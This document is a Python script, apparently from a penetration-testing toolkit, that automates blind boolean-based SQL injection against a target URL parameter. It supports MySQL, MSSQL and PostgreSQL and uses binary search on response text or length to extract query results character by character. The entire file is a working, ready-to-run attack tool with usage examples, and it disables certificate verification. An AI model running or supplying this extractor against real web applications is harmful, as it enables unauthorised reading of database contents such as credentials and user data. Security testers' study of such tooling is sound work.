#!/usr/bin/env python3
"""
Blind Boolean-Based SQL Injection Extractor

Description:
    Performs character-by-character data extraction via blind boolean-based
    SQL injection using binary search to minimize request count. Supports
    MySQL, MSSQL, and PostgreSQL syntax. Identifies true/false conditions
    by response length or content pattern matching.

Usage:
    python blind-sqli-extractor.py -u "http://target/page?id=1" -p id \\
        --dbms mysql --query "SELECT user()" --true-match "Welcome"

    python blind-sqli-extractor.py -u "http://target/page?id=1" -p id \\
        --dbms mssql --query "SELECT DB_NAME()" --true-length 5000

Related KB Article:
    webapp-kb/07-injection/sql-injection-blind.md
"""

import argparse
import sys
import requests
import urllib3
import time

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Database-specific substring and ASCII functions
DBMS_SYNTAX = {
    "mysql": {
        "length": "LENGTH(({query}))",
        "char_at": "ASCII(SUBSTRING(({query}),{pos},1))",
        "comment": "-- -",
    },
    "mssql": {
        "length": "LEN(({query}))",
        "char_at": "ASCII(SUBSTRING(({query}),{pos},1))",
        "comment": "--",
    },
    "postgres": {
        "length": "LENGTH(({query})::text)",
        "char_at": "ASCII(SUBSTRING(({query})::text,{pos},1))",
        "comment": "--",
    },
}


def build_condition(operator, value, template, query, pos=1, dbms="mysql"):
    """Build a SQL condition string for injection.

    Args:
        operator: Comparison operator (>, <, =)
        value: Integer value to compare against
        template: DBMS syntax template (length or char_at)
        query: The SQL query to extract data from
        pos: Character position (for char_at)
        dbms: Target DBMS type

    Returns:
        SQL condition string
    """
    syntax = DBMS_SYNTAX[dbms]
    expr = syntax[template].format(query=query, pos=pos)
    comment = syntax["comment"]
    return " AND {expr}{op}{val} {comment}".format(
        expr=expr, op=operator, val=value, comment=comment
    )


def send_payload(url, param, payload, method, true_match, true_length,
                 timeout, cookies, headers, proxies):
    """Send the injection payload and determine true/false.

    Args:
        url: Target URL
        param: Vulnerable parameter name
        payload: SQL injection condition to append
        method: HTTP method (GET or POST)
        true_match: String pattern indicating true condition
        true_length: Response length threshold for true condition
        timeout: Request timeout in seconds
        cookies: Cookie dict
        headers: Header dict
        proxies: Proxy dict

    Returns:
        Boolean indicating if condition was true
    """
    try:
        if method.upper() == "GET":
            # Append payload to the parameter value in the URL
            parts = url.split("?", 1)
            base = parts[0]
            params = {}
            if len(parts) > 1:
                for p in parts[1].split("&"):
                    k, v = p.split("=", 1)
                    params[k] = v
            params[param] = params.get(param, "1") + payload
            resp = requests.get(base, params=params, cookies=cookies,
                                headers=headers, proxies=proxies,
                                timeout=timeout, verify=False)
        else:
            data = {param: "1" + payload}
            resp = requests.post(url, data=data, cookies=cookies,
                                 headers=headers, proxies=proxies,
                                 timeout=timeout, verify=False)

        if true_match:
            return true_match in resp.text
        if true_length:
            return len(resp.text) >= true_length
        return False
    except requests.RequestException as e:
        print("[!] Request error: %s" % e)
        return False


def extract_length(url, param, query, args):
    """Determine the length of the query result using binary search.

    Returns:
        Integer length of the query result
    """
    print("[*] Determining result length...")
    low, high = 0, 256
    while low < high:
        mid = (low + high) // 2
        cond = build_condition(">", mid, "length", query, dbms=args.dbms)
        if send_payload(url, param, cond, args.method, args.true_match,
                        args.true_length, args.timeout, {}, {}, {}):
            low = mid + 1
        else:
            high = mid
        time.sleep(args.delay)
    print("[+] Result length: %d" % low)
    return low


def extract_char(url, param, query, pos, args):
    """Extract a single character at the given position using binary search.

    Args:
        pos: 1-based character position

    Returns:
        Extracted character string
    """
    low, high = 32, 126
    while low < high:
        mid = (low + high) // 2
        cond = build_condition(">", mid, "char_at", query, pos=pos, dbms=args.dbms)
        if send_payload(url, param, cond, args.method, args.true_match,
                        args.true_length, args.timeout, {}, {}, {}):
            low = mid + 1
        else:
            high = mid
        time.sleep(args.delay)
    return chr(low)


def main():
    parser = argparse.ArgumentParser(
        description="Blind Boolean-Based SQL Injection Extractor"
    )
    parser.add_argument("-u", "--url", required=True,
                        help="Target URL with vulnerable parameter")
    parser.add_argument("-p", "--param", required=True,
                        help="Vulnerable parameter name")
    parser.add_argument("--query", required=True,
                        help="SQL query to extract (e.g., 'SELECT user()')")
    parser.add_argument("--dbms", choices=["mysql", "mssql", "postgres"],
                        default="mysql", help="Target DBMS (default: mysql)")
    parser.add_argument("--method", choices=["GET", "POST"], default="GET",
                        help="HTTP method (default: GET)")
    parser.add_argument("--true-match", default=None,
                        help="String present in response when condition is true")
    parser.add_argument("--true-length", type=int, default=None,
                        help="Min response length indicating true condition")
    parser.add_argument("--delay", type=float, default=0.0,
                        help="Delay between requests in seconds")
    parser.add_argument("--timeout", type=int, default=10,
                        help="Request timeout in seconds")

    args = parser.parse_args()

    if not args.true_match and not args.true_length:
        print("[!] Must specify --true-match or --true-length")
        sys.exit(1)

    print("[*] Target: %s | Param: %s | DBMS: %s" % (args.url, args.param, args.dbms))

    result_len = extract_length(args.url, args.param, args.query, args)
    if result_len == 0:
        print("[-] Query returned empty result")
        sys.exit(0)

    extracted = []
    print("[*] Extracting %d characters..." % result_len)
    for pos in range(1, result_len + 1):
        ch = extract_char(args.url, args.param, args.query, pos, args)
        extracted.append(ch)
        sys.stdout.write("\r[+] Progress: %s" % "".join(extracted))
        sys.stdout.flush()

    print("\n[+] Extracted value: %s" % "".join(extracted))


if __name__ == "__main__":
    main()
